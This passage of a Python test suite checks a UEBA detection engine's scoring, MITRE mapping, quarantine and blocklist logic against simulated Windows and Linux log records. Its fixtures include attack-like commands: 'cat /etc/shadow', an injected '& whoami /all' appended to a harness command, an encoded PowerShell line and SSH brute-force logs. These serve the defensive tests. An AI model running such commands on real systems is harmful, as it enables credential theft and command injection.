    probe_cmds = " ".join((res_probe.get("forensic") or {}).get("sample_command_lines", []))
    probe_rules = list((res_probe.get("forensic") or {}).get("triggered_wazuh_rules", []))
    standalone_probe = _evaluate_collector_records(engine, probe_events[1:], user_id="user_01")

    # Kontrol negatif: 4625 nyata (LogonType != 2, target != subject, IP eksternal, atau path non-ProgramFiles) tidak tersaring
    real_4625_variants = [
        ("user_01", _win_rec("4625", {"subjectUserName": "user_01", "targetUserName": "user_01", "logonType": "3", "ipAddress": "127.0.0.1", "processName": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"}, channel="Security", rule_id="60122", second=20)),
        ("user_01", _win_rec("4625", {"subjectUserName": "user_01", "targetUserName": "user_01", "logonType": "2", "ipAddress": "198.51.100.77", "processName": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"}, channel="Security", rule_id="60122", second=22)),
        ("user_02", _win_rec("4625", {"subjectUserName": "user_01", "targetUserName": "user_02", "logonType": "2", "ipAddress": "127.0.0.1", "processName": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"}, channel="Security", rule_id="60122", second=24)),
        ("__unauthenticated_win__", _win_rec("4625", {"subjectUserName": "user_01", "targetUserName": "administrator", "logonType": "2", "ipAddress": "127.0.0.1", "processName": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"}, channel="Security", rule_id="60122", second=26)),
        ("user_01", _win_rec("4625", {"subjectUserName": "user_01", "targetUserName": "user_01", "logonType": "2", "ipAddress": "-", "processName": "C:\\Temp\\msedge.exe"}, channel="Security", rule_id="60122", second=28)),
    ]
    neg_counts = [
        int(_evaluate_collector_records(engine, [ev], user_id=expected_uid).get("features", {}).get("failed_logon_count", 0))
        for expected_uid, ev in real_4625_variants
    ]

    probe_ok = (
        not res_probe.get("filtered_completely")
        and res_probe["features"].get("logon_count") == 1
        and res_probe["features"].get("failed_logon_count") == 0
        and res_probe["severity"] == "NORMAL"
        and res_probe["score"] < 65.0
        and not res_probe["mitre_ids"]
        and not res_probe["is_quarantined"]
        and "4625" not in probe_cmds
        and "60122" not in probe_rules
        and standalone_probe.get("filtered_completely") is True
        and standalone_probe["severity"] == "NORMAL"
        and neg_counts == [1, 1, 1, 1, 1]
    )
    checks.append((
        "win_browser_4625_self_probe_filtered",
        probe_ok,
        f"failed={res_probe['features'].get('failed_logon_count')} sev={res_probe['severity']} standalone_filtered={standalone_probe.get('filtered_completely')} neg={neg_counts}",
    ))

    return checks


def run_linux_ssh_bucket_and_delete_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """
    Verifikasi 3 langkah penanganan bucket & 1x gagal SSH Linux:
      1. 1x SSH gagal / invalid user (rule 5710) tetap NORMAL (<65.0), 0 MITRE, & tidak dikarantina.
      2. >=3x SSH gagal memicu T1110 + WARNING/CRITICAL + karantina.
      3. Bucket __unauthenticated_ssh__ tidak memblokir status MATURE agent & dapat dihapus aman oleh admin.
    """
    checks: List[Tuple[str, bool, str]] = []

    def _linux_ssh_fail_rec(raw_user: str, src_ip: str, *, rule_id: str = "5710", second: int = 10) -> Dict[str, Any]:
        return {
            "timestamp": _ts(hour=11, minute=35, second=second),
            "agent": {"id": "001", "name": "LIN-AZURE-01"},
            "rule": {"id": rule_id, "level": 5},
            "decoder": {"name": "sshd"},
            "location": "/var/log/auth.log",
            "data": {"srcip": src_ip},
            "full_log": f"Dec 16 11:35:{second:02d} LIN-AZURE-01 sshd[9101]: Failed password for invalid user {raw_user} from {src_ip} port 51234 ssh2",
        }

    # 1. 1x salah username SSH (rule 5710 -> NORMAL, no T1110 FP)
    res_1x = _evaluate_collector_records(
        engine,
        [_linux_ssh_fail_rec("manager", "100.88.12.4", rule_id="5710", second=5)],
        os_type="linux",
        agent_id="LIN-AZURE-01",
        user_id="__unauthenticated_ssh__",
    )
    ok_1x = (
        res_1x["score"] < 65.0
        and res_1x["severity"] == "NORMAL"
        and "T1110" not in res_1x["mitre_ids"]
        and not res_1x["is_quarantined"]
    )
    checks.append(("linux_single_ssh_typo_5710", ok_1x, f"score={res_1x['score']:.2f} sev={res_1x['severity']} mitre={res_1x['mitre_ids']}"))

    # 2. >=3x gagal SSH (brute force nyata -> WARNING + T1110 + quarantined)
    res_3x = _evaluate_collector_records(
        engine,
        [
            _linux_ssh_fail_rec("admin", "198.51.100.77", rule_id="5710", second=1),
            _linux_ssh_fail_rec("root", "198.51.100.77", rule_id="5710", second=4),
            _linux_ssh_fail_rec("oracle", "198.51.100.77", rule_id="5712", second=7),
        ],
        os_type="linux",
        agent_id="LIN-AZURE-01",
        user_id="__unauthenticated_ssh__",
    )
    ok_3x = (
        res_3x["score"] >= 78.5
        and res_3x["severity"] in {"WARNING", "CRITICAL"}
        and "T1110" in res_3x["mitre_ids"]
        and bool(res_3x["is_quarantined"])
    )
    checks.append(("linux_ssh_bruteforce_3x", ok_3x, f"score={res_3x['score']:.2f} sev={res_3x['severity']} mitre={res_3x['mitre_ids']}"))

    # 3. Bucket __unauthenticated_ssh__ dikecualikan dari MATURE host & aman dihapus oleh super_admin
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmpdir:
        test_db = Path(tmpdir) / "ueba_bucket_test.db"
        init_db(test_db)
        upsert_agent(
            agent_id="LIN-AZURE-01",
            os_type="linux",
            ip_address="100.67.227.88",
            group_name="linux-group",
            wazuh_status="active",
            baseline_status="PROFILING",
            agent_source="wazuh_live",
            db_path=test_db,
        )
        # Seed lin_user01 seolah sudah mencapai MATURE
        dummy_feats = {k: 0.0 for k in LinuxFeaturesInput.model_fields}
        dummy_feats.update({"total_events": 10.0, "ssh_logon_count": 1.0, "avg_hour": 10.0, "unique_commands": 5.0})
        save_evaluation_record(
            evaluation_id="eval-lin-01",
            agent_id="LIN-AZURE-01",
            host="LIN-AZURE-01",
            user_id="lin_user01",
            os_type="linux",
            window_start="2026-12-16T10:00:00+08:00",
            window_end="2026-12-16T11:00:00+08:00",
            features_dict=dummy_feats,
            pred_result=engine.evaluate_linux_profiling(dummy_feats, "Linux_Standard_User", []),
            profile_baseline="Linux_Standard_User",
            forensic_dict={"sample_command_lines": ["ls -la"], "triggered_wazuh_rules": ["80792"]},
            baseline_state_at_eval="MATURE",
            is_quarantined=False,
            db_path=test_db,
        )
        with get_connection(test_db) as conn:
            conn.execute(
                "UPDATE users_profile SET baseline_status = 'MATURE', clean_window_count = 55, observation_days = 7 WHERE agent_id = 'LIN-AZURE-01' AND user_id = 'lin_user01';"
            )
            conn.commit()

        # Simpan __unauthenticated_ssh__ (1x quarantined alert)
        bf_mitre = map_forensic_to_mitre(res_3x["forensic"], res_3x["features"], res_3x["severity"], os_type="linux")
        bf_pred = engine.evaluate_linux_profiling(res_3x["features"], "Linux_Standard_User", bf_mitre)
        eval_id = save_evaluation_record(
            evaluation_id="eval-unauth-ssh-01",
            agent_id="LIN-AZURE-01",
            host="LIN-AZURE-01",
            user_id="__unauthenticated_ssh__",
            os_type="linux",
            window_start="2026-12-16T11:00:00+08:00",
            window_end="2026-12-16T12:00:00+08:00",
            features_dict=res_3x["features"],
            pred_result=bf_pred,
            profile_baseline="Linux_Standard_User",
            forensic_dict=res_3x["forensic"],
            baseline_state_at_eval="NEW",
            is_quarantined=True,
            db_path=test_db,
        )
        insert_alert_record(
            evaluation_id=eval_id,
            agent_id="LIN-AZURE-01",
            user_id="__unauthenticated_ssh__",
            severity_level="WARNING",
            risk_score=float(bf_pred["hybrid_ensemble"]["combined_risk_score"]),
            target_channel="telegram_soc",
            delivery_status="SIMULATED",
            message_preview="SSH Brute Force",
            db_path=test_db,
        )
        lc = update_baseline_lifecycle(
            agent_id="LIN-AZURE-01",
            user_id="__unauthenticated_ssh__",
            profile_baseline="Linux_Standard_User",
            window_start="2026-12-16T11:00:00+08:00",
            is_quarantined=True,
            quarantine_reasons=["MITRE_MATCH(T1110)"],
            db_path=test_db,
        )

        agents_list = [a for a in fetch_agents(include_simulated=False, db_path=test_db) if a["agent_id"] == "LIN-AZURE-01"]
        mon_users = int(agents_list[0]["monitored_users"]) if agents_list else -1
        ag_bstatus = str(agents_list[0]["baseline_status"]) if agents_list else "?"
        profs = fetch_users_profiles(agent_id="LIN-AZURE-01", db_path=test_db)
        bucket_prof = next((p for p in profs if p["user_id"] == "__unauthenticated_ssh__"), None)

        prev = get_agent_user_deletion_preview("LIN-AZURE-01", "__unauthenticated_ssh__", db_path=test_db)
        blocked_without_purge = False
        try:
            delete_agent_user_safely("LIN-AZURE-01", "__unauthenticated_ssh__", purge_history=False, db_path=test_db)
        except RuntimeError:
            blocked_without_purge = True

        deleted = delete_agent_user_safely("LIN-AZURE-01", "__unauthenticated_ssh__", purge_history=True, db_path=test_db)
        profs_after = fetch_users_profiles(agent_id="LIN-AZURE-01", db_path=test_db)

        bucket_ok = (
            lc["entity_baseline_status"] == "NEW"
            and lc["agent_baseline_status"] == "MATURE"
            and ag_bstatus == "MATURE"
            and mon_users == 1
            and bucket_prof is not None
            and bool(bucket_prof.get("is_security_bucket"))
            and prev is not None
            and prev["evaluations_count"] == 1
            and prev["alerts_count"] == 1
            and blocked_without_purge
            and deleted is not None
            and deleted["deleted_users"] == 1
            and deleted["deleted_alerts"] == 1
            and deleted["agent_baseline_status"] == "MATURE"
            and len(profs_after) == 1
            and profs_after[0]["user_id"] == "lin_user01"
        )
        checks.append((
            "security_bucket_maturity_and_delete",
            bucket_ok,
            f"ag_status={ag_bstatus} mon_users={mon_users} blocked_no_purge={blocked_without_purge} remaining={[p['user_id'] for p in profs_after]}",
        ))

    return checks


def run_win_priv_staff_tolerance_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    checks: List[Tuple[str, bool, str]] = []

    # 1. Exact numeric vector untuk aktivitas lembur user_03 (Privileged_Staff)
    priv_overtime_feats = WindowsV3FeaturesInput(
        total_events=22,
        logon_count=1,
        privileged_logon_count=2,
        failed_logon_count=0,
        off_hours_events=22,
        is_weekend=0,
        avg_hour=18.66,
        unique_processes=6,
        process_diversity=0.2727,
        unique_targets=4,
        recon_or_admin_cmd_count=5,
        object_access_denied_count=0,
        archive_or_nonbrowser_net_count=0,
        admin_cmd_ratio=0.2273,
        remote_or_explicit_logon_count=0,
        persistence_or_account_mod_count=0,
        encoded_or_lolbin_count=0,
        unseen_process_count=0,
    ).model_dump()
    fe_priv = {
        "sample_command_lines": [
            "powershell.exe -NoProfile -File C:\\UEBA-Lab\\Scripts\\priv_ops_audit.ps1",
            "sc.exe query WazuhSvc",
        ],
        "triggered_wazuh_rules": ["60118", "60119", "92004"],
    }
    pred_priv = engine.evaluate_windows_v3_profiling(
        priv_overtime_feats, "Privileged_Staff", [], forensic_evidence=fe_priv
    )
    score_priv = float(pred_priv["hybrid_ensemble"]["combined_risk_score"])
    sev_priv = pred_priv["hybrid_ensemble"]["severity"]
    q_priv, _ = evaluate_sanitization_gate(score_priv, 0.0, sev_priv, [], fe_priv, features_dict=priv_overtime_feats)
    checks.append((
        "priv_staff_overtime_routine_normal",
        sev_priv == "NORMAL" and 18.0 <= score_priv <= 45.0 and score_priv < 65.0 and not q_priv,
        f"score={score_priv:.2f} sev={sev_priv} quarantined={q_priv}",
    ))

    # 2. Standalone --session-worker (cmd.exe /c + python.exe) tersaring 100%, tanpa menyaring payload injeksi
    harness_only = [
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\user_03",
                "parentImage": "C:\\Windows\\System32\\OpenSSH\\sshd.exe",
                "image": "C:\\Windows\\System32\\cmd.exe",
                "commandLine": '"c:\\windows\\system32\\cmd.exe" /c ""C:\\Program Files\\Python313\\python.exe" "C:\\UEBA-Lab\\Scripts\\ueba_windows_daemon.py" --session-worker"',
            },
            second=1,
        ),
        _win_rec(
            "4688",
            {
                "subjectUserName": "user_03",
                "newProcessName": "C:\\Program Files\\Python313\\python.exe",
                "commandLine": '"C:\\Program Files\\Python313\\python.exe" "C:\\UEBA-Lab\\Scripts\\ueba_windows_daemon.py" --session-worker',
            },
            channel="Security",
            rule_id="60107",
            second=2,
        ),
    ]
    res_harness = _evaluate_collector_records(engine, harness_only, user_id="user_03")
    spoofed_harness = [
        _win_rec("4624", {"targetUserName": "user_03", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\user_03",
                "parentImage": "C:\\Windows\\System32\\OpenSSH\\sshd.exe",
                "image": "C:\\Windows\\System32\\cmd.exe",
                "commandLine": "cmd.exe /c python.exe C:\\UEBA-Lab\\Scripts\\ueba_windows_daemon.py --session-worker & whoami /all",
            },
            second=3,
        ),
    ]
    res_spoofed = _evaluate_collector_records(engine, spoofed_harness, user_id="user_03")
    checks.append((
        "session_worker_harness_filter",
        res_harness["filtered_completely"]
        and not res_spoofed["filtered_completely"]
        and "T1087" in res_spoofed["mitre_ids"],
        f"harness_filtered={res_harness['filtered_completely']} spoof_mitre={res_spoofed['mitre_ids']}",
    ))

    # 3. Lonjakan ekstrem admin (recon >= 10 atau ratio > 0.50) tetap eskalasi WARNING & karantina
    feats_spike_cnt = dict(priv_overtime_feats, recon_or_admin_cmd_count=10, admin_cmd_ratio=0.35)
    pred_cnt = engine.evaluate_windows_v3_profiling(feats_spike_cnt, "Privileged_Staff", [], forensic_evidence=fe_priv)
    score_cnt = float(pred_cnt["hybrid_ensemble"]["combined_risk_score"])
    sev_cnt = pred_cnt["hybrid_ensemble"]["severity"]
    q_cnt, _ = evaluate_sanitization_gate(score_cnt, 0.0, sev_cnt, [], fe_priv, features_dict=feats_spike_cnt)

    feats_spike_ratio = dict(priv_overtime_feats, recon_or_admin_cmd_count=6, admin_cmd_ratio=0.60)
    pred_ratio = engine.evaluate_windows_v3_profiling(feats_spike_ratio, "Privileged_Staff", [], forensic_evidence=fe_priv)
    score_ratio = float(pred_ratio["hybrid_ensemble"]["combined_risk_score"])
    sev_ratio = pred_ratio["hybrid_ensemble"]["severity"]
    q_ratio, _ = evaluate_sanitization_gate(score_ratio, 0.0, sev_ratio, [], fe_priv, features_dict=feats_spike_ratio)
    checks.append((
        "priv_staff_extreme_spike_escalates",
        score_cnt >= 78.5 and sev_cnt in {"WARNING", "CRITICAL"} and q_cnt
        and score_ratio >= 78.5 and sev_ratio in {"WARNING", "CRITICAL"} and q_ratio,
        f"recon10=({score_cnt:.2f},{sev_cnt},{q_cnt}) ratio60=({score_ratio:.2f},{sev_ratio},{q_ratio})",
    ))

    # 4. Sinyal serangan/MITRE nyata pada user_03 tetap CRITICAL/WARNING & General_Staff tidak dilonggarkan
    atk_priv_events = [
        _win_rec("4624", {"targetUserName": "user_03", "logonType": "2", "ipAddress": "127.0.0.1"}, channel="Security", rule_id="60118", second=1),
        _win_rec("4672", {"targetUserName": "user_03"}, channel="Security", rule_id="60119", second=2),
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\user_03",
                "parentImage": "C:\\Windows\\System32\\cmd.exe",
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "commandLine": "powershell.exe -enc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBzACAANQA=",
            },
            rule_id="92032",
            second=5,
        ),
    ]
    res_priv_atk = _evaluate_collector_records(engine, atk_priv_events, user_id="user_03")
    pred_std_strict = engine.evaluate_windows_v3_profiling(
        dict(priv_overtime_feats, privileged_logon_count=0), "General_Staff", [], forensic_evidence=fe_priv
    )
    score_std = float(pred_std_strict["hybrid_ensemble"]["combined_risk_score"])
    q_std, _ = evaluate_sanitization_gate(
        score_std, 0.0, pred_std_strict["hybrid_ensemble"]["severity"], [], fe_priv, features_dict=priv_overtime_feats
    )
    checks.append((
        "priv_staff_attack_and_std_strictness",
        res_priv_atk["score"] >= 78.5
        and res_priv_atk["severity"] in {"WARNING", "CRITICAL"}
        and res_priv_atk["is_quarantined"]
        and "T1059.001" in res_priv_atk["mitre_ids"]
        and score_std >= 65.0
        and q_std,
        f"priv_atk=({res_priv_atk['score']:.2f},{res_priv_atk['mitre_ids']}) std_strict=({score_std:.2f},q={q_std})",
    ))

    return checks


def run_dynamic_production_user_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Verifikasi pemrosesan akun & agent produksi dinamis (tanpa hardcode lab) + blocklist akun sistem."""
    checks: List[Tuple[str, bool, str]] = []

    # 1. Linux produksi dinamis: agent_id='PROD-LIN-99', user_id='devops_rani'
    pam_open = {
        "timestamp": _ts(hour=10, minute=5, second=1),
        "agent": {"id": "099", "name": "PROD-LIN-99"},
        "rule": {"id": "5501", "level": 3},
        "decoder": {"name": "pam"},
        "location": "/var/log/auth.log",
        "full_log": "pam_unix(sshd:session): session opened for user devops_rani(uid=1001) by (uid=0)",
    }
    ssh_ok = {
        "timestamp": _ts(hour=10, minute=5, second=2),
        "agent": {"id": "099", "name": "PROD-LIN-99"},
        "rule": {"id": "5715", "level": 3},
        "decoder": {"name": "sshd"},
        "location": "/var/log/auth.log",
        "data": {"srcip": "100.64.0.44"},
        "full_log": "Accepted publickey for devops_rani from 100.64.0.44 port 51234 ssh2",
    }
    prod_lin_norm = [
        pam_open,
        ssh_ok,
        _linux_exec_rec("git status", "/usr/bin/git", auid="1001", agent_id="PROD-LIN-99", second=10),
        _linux_exec_rec("pytest -q", "/usr/bin/pytest", auid="1001", agent_id="PROD-LIN-99", second=14),
    ]
    res_rani = _evaluate_collector_records(
        engine, prod_lin_norm, os_type="linux", agent_id="PROD-LIN-99", user_id="devops_rani"
    )
    prod_lin_atk = [
        pam_open,
        _linux_exec_rec("cat /etc/shadow", "/usr/bin/cat", auid="1001", agent_id="PROD-LIN-99", second=20),
    ]
    res_rani_atk = _evaluate_collector_records(
        engine, prod_lin_atk, os_type="linux", agent_id="PROD-LIN-99", user_id="devops_rani"
    )

    # Uji sebelum PAM session-open: uid=1001 pada PROD-LIN-99 tidak boleh dibajak menjadi 'lin_user01'
    with tempfile.TemporaryDirectory() as tmp_uid:
        col_uid = CrossOSCollector(state_path=Path(tmp_uid) / "collector_state.json")
        col_uid.ingest_line(json.dumps(_linux_exec_rec("ls -la", "/usr/bin/ls", auid="1001", agent_id="PROD-LIN-99", second=3)))
        prod_bucket_users = sorted({b.user_id for b in col_uid.open_buckets.values() if b.agent_id == "PROD-LIN-99"})
        col_uid.ingest_line(json.dumps(_linux_exec_rec("ls -la", "/usr/bin/ls", auid="1001", agent_id="LIN-AZURE-01", second=4)))
        lab_bucket_users = sorted({b.user_id for b in col_uid.open_buckets.values() if b.agent_id == "LIN-AZURE-01"})

    # Uji config override + persistensi profil DB agar peran eksplisit admin nyata tidak tertimpa balik
    with tempfile.TemporaryDirectory() as tmp_role:
        tmp_rules_path = Path(tmp_role) / "ueba_rules.json"
        base_rules = json.loads((ROOT_DIR / "config" / "ueba_rules.json").read_text(encoding="utf-8"))
        base_rules["entity_roles"]["user_profile_overrides"] = {"prod-lin-99::devops_rani": "Linux_Sudoer_Admin"}
        tmp_rules_path.write_text(json.dumps(base_rules), encoding="utf-8")
        col_role = CrossOSCollector(state_path=Path(tmp_role) / "collector_state.json", rules_path=tmp_rules_path)
        col_role.ingest_line(json.dumps(pam_open))
        col_role.ingest_line(json.dumps(_linux_exec_rec("sudo systemctl status nginx", "/usr/bin/sudo", auid="1001", agent_id="PROD-LIN-99", second=12)))
        role_bucket = next(iter(col_role.open_buckets.values()))
        role_payload, _ = col_role.build_evaluate_payload(role_bucket)

        db_role_path = Path(tmp_role) / "test_role.db"
        init_db(db_role_path)
        upsert_agent("PROD-LIN-99", agent_name="PROD-LIN-99", os_type="linux", ip_address="100.64.0.44", group_name="linux-group", db_path=db_role_path)
        pred_adm = engine.evaluate_linux_profiling(res_rani["features"], "Linux_Sudoer_Admin", [])
        save_evaluation_record(
            evaluation_id="eval-role-1",
            user_id="devops_rani",
            profile_baseline="Linux_Sudoer_Admin",
            host="PROD-LIN-99",
            agent_id="PROD-LIN-99",
            os_type="linux",
            window_start=_ts(hour=9, minute=0, second=0),
            window_end=_ts(hour=10, minute=0, second=0),
            features_dict=res_rani["features"],
            pred_result=pred_adm,
            forensic_dict=res_rani["forensic"],
            baseline_state_at_eval="PROFILING",
            is_quarantined=False,
            preserve_existing_profile=False,
            db_path=db_role_path,
        )
        # Kiriman collector berikutnya dengan default otomatis (auto_default) wajib mempertahankan Linux_Sudoer_Admin di DB
        save_evaluation_record(
            evaluation_id="eval-role-2",
            user_id="devops_rani",
            profile_baseline="Linux_Standard_User",
            host="PROD-LIN-99",
            agent_id="PROD-LIN-99",
            os_type="linux",
            window_start=_ts(hour=10, minute=0, second=0),
            window_end=_ts(hour=11, minute=0, second=0),
            features_dict=res_rani["features"],
            pred_result=pred_adm,
            forensic_dict=res_rani["forensic"],
            baseline_state_at_eval="PROFILING",
            is_quarantined=False,
            preserve_existing_profile=True,
            db_path=db_role_path,
        )
        db_prof_after = get_user_profile_baseline("PROD-LIN-99", "devops_rani", db_path=db_role_path)

    schema_req_rani = EvaluateRequest(
        window_start=_ts(hour=10, minute=0, second=0),
        window_end=_ts(hour=11, minute=0, second=0),
        agent_id="PROD-LIN-99",
        os_type="linux",
        user_id="devops_rani",
        features=res_rani["features"],
    )
    rani_ok = (
        res_rani["severity"] == "NORMAL"
        and res_rani["score"] < 65.0
        and not res_rani["is_quarantined"]
        and res_rani_atk["score"] >= 78.5
        and "T1003.008" in res_rani_atk["mitre_ids"]
        and res_rani_atk["is_quarantined"]
        and prod_bucket_users == ["uid_1001"]
        and lab_bucket_users == ["lin_user01"]
        and role_payload.get("profile_baseline") == "Linux_Sudoer_Admin"
        and role_payload.get("profile_source") == "config_rule"
        and db_prof_after == "Linux_Sudoer_Admin"
        and schema_req_rani.profile_baseline == "Linux_Standard_User"
        and schema_req_rani.profile_source == "auto_default"
    )
    checks.append((
        "prod_linux_devops_rani",
        rani_ok,
        f"norm={res_rani['score']:.2f} atk={res_rani_atk['score']:.2f} uid={prod_bucket_users} cfg_role={role_payload.get('profile_baseline')} db_role={db_prof_after}",
    ))

    # 2. Windows produksi dinamis: agent_id='PROD-WIN-99', user_id='budi.santoso'
    budi_norm_events = [
        _win_rec(
            "4624",
            {"targetUserName": "ACME\\budi.santoso", "targetUserSid": "S-1-5-21-998877-1122-3344-1042", "logonType": "2", "ipAddress": "127.0.0.1"},
            channel="Security",
            rule_id="60118",
            agent_id="PROD-WIN-99",
            second=1,
        ),
        _win_rec(
            "1",
            {"user": "ACME\\budi.santoso", "parentImage": "C:\\Windows\\explorer.exe", "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "commandLine": '"EXCEL.EXE" "C:\\Users\\budi.santoso\\Documents\\Anggaran.xlsx"'},
            agent_id="PROD-WIN-99",
            second=6,
        ),
        _win_rec(
            "4625",
            {"targetUserName": "budi.santoso", "subStatus": "0xc000006a", "ipAddress": "10.20.30.40"},
            channel="Security",
            rule_id="60122",
            agent_id="PROD-WIN-99",
            second=12,
        ),
    ]
    res_budi = _evaluate_collector_records(
        engine, budi_norm_events, agent_id="PROD-WIN-99", user_id="budi.santoso"
    )
    budi_atk_events = [
        budi_norm_events[0],
        _win_rec(
            "1",
            {"user": "ACME\\budi.santoso", "parentImage": "C:\\Windows\\System32\\cmd.exe", "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "commandLine": "powershell.exe -enc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBzACAANQA="},
            rule_id="92032",
            agent_id="PROD-WIN-99",
            second=18,
        ),
    ]
    res_budi_atk = _evaluate_collector_records(
        engine, budi_atk_events, agent_id="PROD-WIN-99", user_id="budi.santoso"
    )
    # 4625 untuk 'user_01' pada PROD-WIN-99 (bukan host lab) wajib kolaps ke __unauthenticated_win__
    with tempfile.TemporaryDirectory() as tmp_w:
        col_w = CrossOSCollector(state_path=Path(tmp_w) / "collector_state.json")
        col_w.ingest_line(json.dumps(_win_rec("4625", {"targetUserName": "user_01", "ipAddress": "198.51.100.88"}, channel="Security", rule_id="60122", agent_id="PROD-WIN-99", second=5)))
        prod_win_4625_users = sorted({b.user_id for b in col_w.open_buckets.values() if b.agent_id == "PROD-WIN-99"})

    budi_ok = (
        res_budi["bucket"] is not None
        and res_budi["bucket"].profile_baseline == "General_Staff"
        and res_budi["features"].get("failed_logon_count") == 1
        and res_budi["severity"] == "NORMAL"
        and res_budi["score"] < 65.0
        and not res_budi["is_quarantined"]
        and res_budi_atk["score"] >= 78.5
        and "T1059.001" in res_budi_atk["mitre_ids"]
        and res_budi_atk["is_quarantined"]
        and prod_win_4625_users == ["__unauthenticated_win__"]
    )
    checks.append((
        "prod_windows_budi_santoso",
        budi_ok,
        f"norm={res_budi['score']:.2f} atk={res_budi_atk['score']:.2f} nonlab_4625={prod_win_4625_users}",
    ))

    # 3. Verifikasi blocklist akun sistem non-manusia vs akun manusia nyata
    win_noise = ["SYSTEM", "NT AUTHORITY\\SYSTEM", "LOCAL SERVICE", "NETWORK SERVICE", "Window Manager\\DWM-4", "DWM-9", "UMFD-5", "PROD-WIN-99$", "sshd_42"]
    lin_noise = ["root", "www-data", "nobody", "systemd-journald", "systemd-network", "-1", "(unset)", "4294967295"]
    humans_win = ["budi.santoso", "admin_ti", "ACME\\siti.systemd"]
    humans_lin = ["devops_rani", "admin_ti", "siti.systemd"]

    with tempfile.TemporaryDirectory() as tmp_sys:
        col_sys = CrossOSCollector(state_path=Path(tmp_sys) / "collector_state.json")
        col_sys.ingest_line(json.dumps({
            "timestamp": _ts(hour=10, minute=10, second=1),
            "agent": {"id": "099", "name": "PROD-LIN-99"},
            "rule": {"id": "80792", "level": 3},
            "decoder": {"name": "auditd"},
            "location": "/var/log/audit/audit.log",
            "data": {"audit": {"auid": "4294967295", "key": "ueba_exec", "exe": "/usr/sbin/cron", "execve": {"a0": "cron"}}},
            "full_log": 'type=EXECVE msg=audit(1797000000.100:200): key="ueba_exec" auid=4294967295',
        }))
        col_sys.ingest_line(json.dumps(_win_rec("1", {"user": "Window Manager\\DWM-4", "image": "C:\\Windows\\System32\\dwm.exe", "commandLine": "dwm.exe"}, agent_id="PROD-WIN-99", second=2)))
        sys_buckets = len(col_sys.open_buckets)

    blocklist_ok = (
        all(normalize_win_user(x) == "" for x in win_noise)
        and all(normalize_linux_user(x) == "" for x in lin_noise)
        and all(normalize_win_user(x) != "" for x in humans_win)
        and all(normalize_linux_user(x) != "" for x in humans_lin)
        and sys_buckets == 0
    )
    checks.append((
        "system_account_blocklist_and_humans_preserved",
        blocklist_ok,
        f"sys_buckets={sys_buckets} win_noise_blocked={len(win_noise)} lin_noise_blocked={len(lin_noise)}",
    ))

    return checks


def run_dataset_export_pipeline_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Uji DS-02 s/d DS-07 untuk Pipeline Ekspor Dataset ML ke Google Colab (Jalur B & C)."""
    import csv as _csv
    import gzip as _gzip
    import hashlib as _hashlib
    import io as _io
    import os as _os
    import zipfile as _zipfile
    from fastapi.testclient import TestClient
    import backend.database as _db_mod
    import backend.main as _main_mod
    from backend.auth_service import get_default_seed_accounts
    from backend.dataset_export_service import RAW_DOWNLOAD_LOCK, ml_ott_store

    checks: List[Tuple[str, bool, str]] = []
    old_main_db = _main_mod.DB_PATH
    old_db_mod_db = _db_mod.DB_PATH
    old_backup_env = _os.environ.get("UEBA_BACKUP_DIR")
    old_log_env = _os.environ.get("UEBA_BACKUP_LOG")

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmpdir:
        tmp_root = Path(tmpdir)
        tmp_db = tmp_root / "test_export_soc.db"
        tmp_backup = tmp_root / "backups"
        (tmp_backup / "wazuh_archives" / "2026" / "Dec").mkdir(parents=True, exist_ok=True)
        (tmp_backup / "db_snapshots").mkdir(parents=True, exist_ok=True)
        tmp_log = tmp_root / "backup.log"
        tmp_log.write_text("2026-12-18T00:35:10+08:00 [OK] Sinkronisasi Google Drive selesai.\n", encoding="utf-8")

        raw_arch_sample = _gzip.compress(b'{"timestamp":"2026-12-18T01:00:00Z","agent":{"name":"LIN-AZURE-01"}}\n')
        (tmp_backup / "wazuh_archives" / "2026" / "Dec" / "ossec-archive-18.json.gz").write_bytes(raw_arch_sample)
        (tmp_backup / "db_snapshots" / "ueba_20261218_003501.db.gz").write_bytes(_gzip.compress(b"SQLITE_BAK"))
        (tmp_backup / "SHA256SUMS.txt").write_text("deadbeef  wazuh_archives/2026/Dec/ossec-archive-18.json.gz\n", encoding="utf-8")
        (tmp_backup / "disallowed.py").write_text("print('blocked')\n", encoding="utf-8")

        _main_mod.DB_PATH = tmp_db
        _db_mod.DB_PATH = tmp_db
        _os.environ["UEBA_BACKUP_DIR"] = str(tmp_backup)
        _os.environ["UEBA_BACKUP_LOG"] = str(tmp_log)
        ml_ott_store._tokens.clear()

        try:
            init_db(tmp_db)
            ensure_seeded(engine, db_path=tmp_db)
            upsert_agent("LIN-AZURE-01", os_type="linux", db_path=tmp_db)
            upsert_agent("LIN-AZURE-02", os_type="linux", db_path=tmp_db)
            upsert_agent("WIN-NEW-03", os_type="windows", db_path=tmp_db)

            # Isi 10 jendela bersih Linux lintas 2 agent + 1 serangan + 1 unauthenticated + 1 schema mismatch
            for day_idx in range(10):
                aid = "LIN-AZURE-01" if day_idx % 2 == 0 else "LIN-AZURE-02"
                uid = "lin_user01" if day_idx % 2 == 0 else "lin_user02"
                prof = "Linux_Standard_User" if day_idx % 2 == 0 else "Linux_Sudoer_Admin"
                ws = f"2026-12-{8 + day_idx:02d}T10:00:00+08:00"
                we = f"2026-12-{8 + day_idx:02d}T11:00:00+08:00"
                feats = LinuxFeaturesInput(
